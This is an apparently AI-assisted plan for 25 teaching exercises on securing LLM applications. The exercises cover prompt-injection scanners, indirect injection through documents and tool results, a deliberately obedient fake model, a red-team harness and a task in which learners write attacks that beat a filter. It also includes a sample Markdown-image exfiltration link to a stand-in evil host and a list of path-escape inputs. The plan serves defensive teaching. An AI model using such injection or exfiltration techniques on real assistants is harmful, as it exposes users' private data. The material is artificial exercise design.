# Problem plan: llm.06 Security for LLM applications (25 problems)

Written with: Claude Code, Sonnet 5.5, 2026-11-29

Rules: [README.md](README.md) (shared, read R1–R5 first) and [dsa.07-problem-plan.md](dsa.07-problem-plan.md) (table format).
Function style. Ids `llm.06.p001` … `p025`, folder `pNNN-slug`. Requires llm.03 and llm.05.

**Mix:** 7 drill, 10 applied, 5 deep, 3 challenge. **Kinds:** 18 code, 4 trace, 3 explain.
**assessment:** explain = p008, trace = p004, fix = p014, build = p025.
**★ core set (write first):** p003, p004, p007, p008, p010, p012, p014, p017, p021, p023, p025.

**Testing notes**
- **The model is a deliberately obedient fake.** The chapter's `obedient_model(messages, tools, system="")` follows any instruction it finds in any text (user, document or tool result) — a worst-case model, not a real one. It, the `ScriptedModel` boundary from llm.05 (`ToolCall`, `ModelReply`, `say`, `call`, `calls`), the Kestrel help desk (`Customer`, orders, documents, `HelpDesk(docs, defenses, model)`, `Defenses.none() / filters_only() / capabilities_only() / full()`, `Outcome`) and the attack list (`Attack`, `ATTACKS`, `BENIGN`, `goal_reached`) go **verbatim into `conftest.py`** when a problem needs the live app. The learner's code receives them as arguments.
- **No real model output and no real attack transcripts.** Attacks are the chapter's scripted strings; anything about real systems is labelled *(general knowledge)*.
- **Path escapes** appear in p023 (attachment reader) with the full list from llm.05: `..`, absolute, `C:\`, UNC, null byte, symlink outside (skip that one test on Windows `OSError`), all in `tmp_path`.
- PII in tests is obviously fake (`asha@example.com`, `+91 98765 00000`, card `4111 1111 1111 1111`). HMAC keys are passed in, never read from the environment.
- The chapter's mini RAG (`RagSystem`, BM25 + LSA) is needed only in p021/p025; keep the document set tiny (≤ 6 docs).

## A. Threat model and injection (Ch. 1–3)

| # | Title | Tier | Kind | Idea / what the tests check | Quality: how to improve | Flexibility: how to improve |
|---|---|---|---|---|---|---|
| 1 | Threat-model one feature ✅ | drill | explain | Ch. 1.1, 1.4: for "summarise my inbox and draft replies", answer the four questions and say which of the three conditions it has (private data, untrusted content, a way to send data out). Checklist: names all three, one concrete attack, one control that removes a condition | Explain with 3 hints and example; add a weak sample answer so learners see the three conditions applied to the inbox feature. | Open answer; extension: threat-model a second feature (calendar booking) and compare which conditions it has. |
| 2 | Trace the normaliser ✅ | drill | trace | `⚠ HAND-TRACE` the chapter's `normalise` and `instructions_in` on 6 strings (zero-width characters, full-width letters, mixed case, base64 payload, Markdown comment, a harmless sentence); printed as `repr` of plain strings | Hand-trace verified by running the problem.md code (matches expected.txt); add a note on which line most learners get wrong. Hint tokens match the expected output completely (100 percent overlap), so the answer is fully spoiled. | Trace by hand or run normalise; add three new strings as self-check. |
| 3 | An injection scanner ✅ | drill | code | `scan_for_injection(text)` → list of matched pattern names after normalising (NFKC, zero-width removal, case) and decoding base64 runs; tests: 8 attacks found, obfuscated forms found, 6 benign texts not flagged | 1 bare assert; the attacks versus benign lists are tested well; add a test that the scanner's pattern names are stable ids. | Regex list or phrase scoring both pass; variant: return a risk score as well as names. |
| 4 | Which attacks get past the filter? ✅ | applied | trace | `assessment = "trace"`. `⚠ HAND-TRACE` for 8 messages print `blocked` or `passed` with the chapter's `scan_for_injection` (some paraphrased attacks pass, one benign message is blocked) | Hand-trace verified by running the problem.md code (matches expected.txt); add a note on which line most learners get wrong. One paraphrase pass and one false positive are the point, good. | Learners may trace by hand or run the filter; extension: write one more paraphrase that passes. |
| 5 | Measure a filter honestly ✅ | applied | code | `filter_report(scan, attacks, benign)` → catch rate, false-positive rate, the list of missed attacks and blocked benign messages; denominators reported; hand-checked on given lists | 3 bare asserts; denominators reported is the lesson, so name that in messages; hand-checked on given lists is good. | Dict or dataclass result passes; variant: add a confidence interval from llm.04. |

## B. Documents and tool results are untrusted (Ch. 4)

| # | Title | Tier | Kind | Idea / what the tests check | Quality: how to improve | Flexibility: how to improve |
|---|---|---|---|---|---|---|
| 6 | Provenance and taint ✅ | drill | code | `ContextItem(text, source)` with sources `system`, `user`, `document`, `tool`; `tainted(items)` true when any non-user, non-system item is present; `args_from_user(args, items)` true only if every argument value appears in a **user** item | 3 bare asserts; source labels are fixed strings, add an unknown source test and say whether it is tainted (statement). | Enum or strings for sources both pass; variant: add trust levels per source. |
| 7 | Quarantine at the door ✅ | applied | code | `quarantine_reasons(text)` at ingestion: hidden instructions, invisible characters, long base64 blobs, links to non-allow-listed domains, text inside HTML comments; returns reasons; clean documents → `[]`; quarantined docs never reach the index (test with a 4-doc ingest) | 8 bare asserts of 22 comparing exact reason lists; order and spelling of reasons pinned, so valid alternatives fail. | Compare as sets or sorted lists; variant: add a risk score per reason. |
| 8 | Why are documents and tool results untrusted? ✅ | drill | explain | `assessment = "explain"` (Ch. 4): the model cannot tell data from instructions; anyone who can write a document or a web page can write to your prompt; filters miss paraphrases; make mistakes harmless instead. Checklist: "indirect injection", "same channel for data and instructions", "provenance", "capabilities over filters" | Explain with checklist and example; add a weak sample answer for self-grading. | Open answer; extension: list three cases where a filter blocks a benign document. |
| 9 | Tool arguments must come from the user ✅ | applied | code | `guard_send_email(call, items, customer)`: the recipient must be the customer's own address **or** appear in a user message; an address found only in a retrieved document is refused with a reason; case-insensitive compare | 3 bare asserts; tuple (True, '') pins the reason string empty on success, which rejects equivalent bool-only return. | Return tuple is stated; accept any case in email comparison; variant: allow cc fields. |

## C. Limiting permissions and data exposure (Ch. 5)

| # | Title | Tier | Kind | Idea / what the tests check | Quality: how to improve | Flexibility: how to improve |
|---|---|---|---|---|---|---|
| 10 | The confused deputy ✅ | drill | code | `lookup_order(orders, customer_id, order_id)`: returns the order only if the customer owns it; "not yours" and "not found" give the **same** message (no enumeration); order ids compared exactly (not by prefix) | 5 bare asserts; same-message rule for not found versus not yours is the lesson; give those asserts messages naming 'enumeration'. | Dict lookup or loop both pass; variant: rate limit repeated lookups. |
| 11 | Recipients and budgets for outbound actions ✅ | applied | code | `OutboundGuard(allowed_domains, max_per_conversation)`: `allow(to)` checks the exact domain (not `endswith` on the raw string: `evil-kestrel.example` and `kestrel.example.evil.com` fail), counts sends per conversation | 9 bare asserts of 18 in a sequence of allow calls; a failing line does not say which of limit, domain or count broke. | Counting per conversation by dict or Counter both pass; variant: per-hour windows with the virtual clock. |
| 12 | The answer is untrusted too ✅ | applied | code | `sanitize_output(text, allowed_hosts)`: removes Markdown images and links to non-allowed hosts (the exfiltration channel: `![x](https://evil.example/?d=SECRET)`), escapes HTML, keeps allowed links; `link_allowed(url)` parses with `urllib.parse` (userinfo `https://kestrel.example@evil.example` is evil) | 5 bare asserts; full-string equality on sanitised Markdown pins exact output formatting such as '[link removed]'. | Accept any placeholder text provided the URL is gone and allowed links remain; variant: sanitise HTML tags too. |
| 13 | Trace the help desk with capabilities only ✅ | deep | trace | `⚠ HAND-TRACE` the `Outcome` fields (`tool calls made`, `blocked`, `leaked`) for 4 attack messages against `HelpDesk(..., Defenses.capabilities_only())` with the obedient model | Hand-trace verified by running the problem.md code (matches expected.txt); add a note on which line most learners get wrong. Four scenario outcomes in 16 lines. | Trace by hand or run the help desk; extension: guess what changes with filters_only. |
| 14 | Fix the help desk ✅ | deep | code | `assessment = "fix"`. Given a `HelpDesk` with three bugs: taint is set for documents but not for **tool results**, the link allow-list uses `startswith("https://kestrel.example")`, and the order lookup reveals whether an order exists. Each test names one bug | Fix problem with 3 bare asserts; check each of the three bugs has its own isolated failing test. | Several fixes pass: urlparse host compare, exact allow-list, or tainted tool results; tests should not pin the diff. |

## D. Secrets, logging and privacy (Ch. 6)

| # | Title | Tier | Kind | Idea / what the tests check | Quality: how to improve | Flexibility: how to improve |
|---|---|---|---|---|---|---|
| 15 | Mask and redact personal data ✅ | drill | code | `mask_email("asha@example.com") == "a***@example.com"`, `redact(text)` replaces emails, phone numbers and card numbers (Luhn-valid 13–19 digits with spaces/dashes) with tags; `pii_found(text)` lists kinds; 10-case table, no false hit on order ids | 3 bare asserts; mask and redact outputs pinned ('a***@...', '[phone]'); Luhn-valid versus invalid cards both tested, good. | Regex plus Luhn passes; variant: IBAN or national id formats. |
| 16 | Canaries: notice a leak ✅ | applied | code | `make_canary(rng)` and `leaked(output, canary)`: detects the canary verbatim, with spaces/dashes between characters, reversed, and base64-encoded; does not fire on a different random canary | 4 bare asserts; the canary checks for reversed and base64 forms are present; add a partial-leak (first half) test with a named message. | Normalised search or multiple encodings both pass; variant: fuzzy match with edit distance. |
| 17 | A privacy-safe log line ✅ | applied | code | `log_record(request, reply, key)` → dict with request id, `user = hmac_sha256(key, user_id)[:16]`, redacted text lengths, tool names, decision; test serialises the log and asserts no email, phone, card or raw user id appears | 3 bare asserts; the 16-hex-char HMAC format is pinned and also tested for no PII, a fair constraint. | Any keyed hash truncated to 16 hex passes; variant: rotate keys with a key id in the log. |
| 18 | What never goes in a prompt ✅ | deep | explain | Ch. 6.1, 6.4: secrets, other customers' data, internal ids that grant access; why "the model is told not to reveal it" is not protection. Checklist: "anything in the prompt can leak", "secrets stay in code/tools", "minimise data", "logs are data too" | Explain with checklist and example; add a weak sample answer so grading is calibrated. | Open answer; extension: classify five items (api key, order id, name, internal id, policy text) as prompt-safe or not. |

## E. The red-team harness and the project (Ch. 7–8)

| # | Title | Tier | Kind | Idea / what the tests check | Quality: how to improve | Flexibility: how to improve |
|---|---|---|---|---|---|---|
| 19 | Did the attack work? ✅ | applied | code | `goal_reached(goal, outcome)` for the chapter's goals (leak another customer's data, email an outsider, reveal the canary, emit an exfiltration link, change an order not owned); tests with hand-built `Outcome`s for each goal, success and failure | 4 bare asserts of 25; goals tested with Outcome fixtures; add a negative case where an answer mentions the goal while refusing. | Substring or structured checks both pass; variant: add a new goal type. |
| 20 | One control removed ✅ | deep | trace | `⚠ HAND-TRACE` the success table printed by a given `summarise(results)` for 4 stacks × 5 attacks (results given as data), including the totals and benign pass rate | Hand-trace verified by running the problem.md code (matches expected.txt); add a note on which line most learners get wrong. Fine as a table reading task. | Compute by hand or code the summary; extension: predict the table with one more defense stack. |
| 21 | A red-team harness ✅ | challenge | code | `run_redteam(make_app, defenses_list, attacks, benign)` → per stack: attacks that succeeded, benign pass rate; report sorted; uses the conftest help desk; tests: `none` loses most attacks, `full` loses none and keeps benign ≥ the chapter's level | 3 bare asserts; asr values pinned with approx; check sorted order of the report is not over-specified. | Any report structure with the same numbers passes; variant: add per-attack breakdown and confidence interval. |
| 22 | Write attacks that beat the filter ✅ | deep | code | the learner writes `ATTACKS = [...]` (3 `Attack` objects) that **succeed against `filters_only`** and **fail against `full`**; the test runs each; message explains which condition was missing | No bare asserts; the strongest idea (write attacks that beat a filter) has a single correct kind of answer, so give the learner a hint for each missing condition. | Open-ended: any three attacks that work against filters_only and fail against full pass; variant: ask for attacks that beat capabilities too. |
| 23 | Attachments: read only inside the folder ✅ | applied | code | `read_attachment(root, name)` for the help desk's attachment tool: every path escape refused (see testing notes), only allow-listed extensions, size cap; files made in `tmp_path` | 3 bare asserts; the alias (symlink) read returns hello from a, which depends on OS symlink support, so Windows may skip or fail. | Different path check designs pass; variant: allow reading a subfolder tree listing. |
| 24 | A security gate in CI ✅ | challenge | code | `security_gate(report, baseline)` fails when any attack newly succeeds, when benign pass rate drops more than a stated tolerance, or when an attack disappeared from the suite (silent deletion); returns readable reasons | 4 bare asserts; reasons[0] text with P7 and disappeared pins wording; add messages and substring checks. | Gate may return tuple or dict if tests adapt; variant: add severity levels per attack. |
| 25 | Red-team and harden the help desk ✅ | challenge | code | `assessment = "build"`: `harden(helpdesk_factory)` returns a help desk with the learner's controls (taint, argument provenance, ownership, outbound allow-list, output sanitising, redacted logs). Tests: every chapter attack plus 3 new hidden ones fail, all benign requests still succeed, logs contain no PII | No bare asserts and 12 tests; strongest problem in the module, but the hidden attack set could be extended with one new attack to avoid learners overfitting the visible ones. | Any combination of controls that meets the stated invariants passes; variant: score by number of controls and cost. |

## Counts check

Tiers: drill 1, 2, 3, 6, 8, 10, 15 (7); applied 4, 5, 7, 9, 11, 12, 16, 17, 19, 23 (10); deep 13, 14, 18, 20, 22 (5); challenge 21, 24, 25 (3). Total 25.
Kinds: trace 2, 4, 13, 20 (4); explain 1, 8, 18 (3); code 18.
One assessment of each kind: explain p008, trace p004, fix p014, build p025.

## Risks and open questions

- The help desk + obedient model + attacks are ≈ 500 lines of chapter code. Copy them once into a shared `conftest.py` text and reuse it byte for byte in p013, p014, p019, p021, p022, p025; note the chapter line range at the top.
- p022 is open-ended: the test must only check behaviour (succeeds vs `filters_only`, fails vs `full`), never the wording of the attack.
- p025 hidden attacks must be variations of the chapter's families (encoded, indirect via document, via tool result, exfil link), not new families the chapter never taught.
- p015 regexes: card detection must use Luhn, or order numbers like `4111-2222` produce false hits; state the rule.

## Module summary

- 06.2 hints contain 100 percent of the expected output tokens: shorten hint 2 first; 06.4, 06.13, 06.20 verified by running.
- Bare asserts in 06.7 (8), 06.11 (9), 06.12, 06.10, 06.16, 06.19, 06.24 (4-5 each): add messages naming the mistake.
- Exact reason or text pins in 06.7, 06.9, 06.12, 06.24: compare sets or substrings so valid alternatives pass.
- 06.22 (write attacks) is open-ended with weak guidance on missing conditions; 06.23 depends on symlink support (Windows).
- 06.25 is solid; add one hidden attack so learners cannot overfit the visible set.
